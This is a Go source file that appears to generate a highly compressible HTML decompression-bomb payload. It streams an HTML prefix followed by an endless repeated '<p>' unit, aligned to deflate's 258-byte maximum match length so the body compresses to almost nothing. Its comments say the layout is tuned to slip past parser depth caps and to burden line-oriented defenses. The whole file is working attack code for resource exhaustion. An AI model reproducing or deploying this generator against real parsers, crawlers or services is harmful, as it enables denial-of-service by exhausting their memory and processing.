package main

import (
	"fmt"
	"io"
	"strings"
)

const (
	// Every repetition of the unit is parsed as one more paragraph, plus an
	// inter-element newline node. Paragraphs close each other, so the open
	// element stack stays flat and parsers with a depth cap still consume the
	// whole document. The newline also feeds line-oriented defenses.
	htmlPrefixBase = `<!doctype html><html><head><title>.</title></head><body>`
	payloadUnit    = "<p>\n"

	payloadUnitLength = 4
	// Align the repeated body to 516 bytes, the least common multiple of the
	// unit length and deflate's maximum match length of 258, so both encoders
	// see whole repetitions.
	payloadAlignment = 516

	minCopyLength  = 2118
	minPayloadSize = uint64(len(htmlPrefixBase) + payloadAlignment - 1 + payloadUnitLength + minCopyLength)
)

type payloadReader struct {
	prefix    string
	size      uint64
	read      uint64
	unitIndex int
}

func newPayloadReader(size uint64) *payloadReader {
	return &payloadReader{prefix: htmlPrefixFor(size), size: size}
}

func (r *payloadReader) Read(destination []byte) (int, error) {
	if r.read == r.size {
		return 0, io.EOF
	}

	length := min(uint64(len(destination)), r.size-r.read)

	for index := range int(length) {
		position := r.read + uint64(index)

		if position < uint64(len(r.prefix)) {
			destination[index] = r.prefix[position]

			continue
		}

		destination[index] = payloadUnit[r.unitIndex]
		r.unitIndex++

		if r.unitIndex == len(payloadUnit) {
			r.unitIndex = 0
		}
	}

	r.read += length

	return int(length), nil
}

func htmlPrefixFor(size uint64) string {
	// Pad so the repeated body is a whole number of aligned units and the
	// document ends with a complete unit instead of a truncated one.
	padding := (size - uint64(len(htmlPrefixBase)) - payloadUnitLength) % payloadAlignment

	return htmlPrefixBase + strings.Repeat(" ", int(padding)) + payloadUnit
}

func validatePayloadSize(size uint64) error {
	if size < minPayloadSize {
		return fmt.Errorf("decoded size must be at least %d bytes", minPayloadSize)
	}

	return nil
}
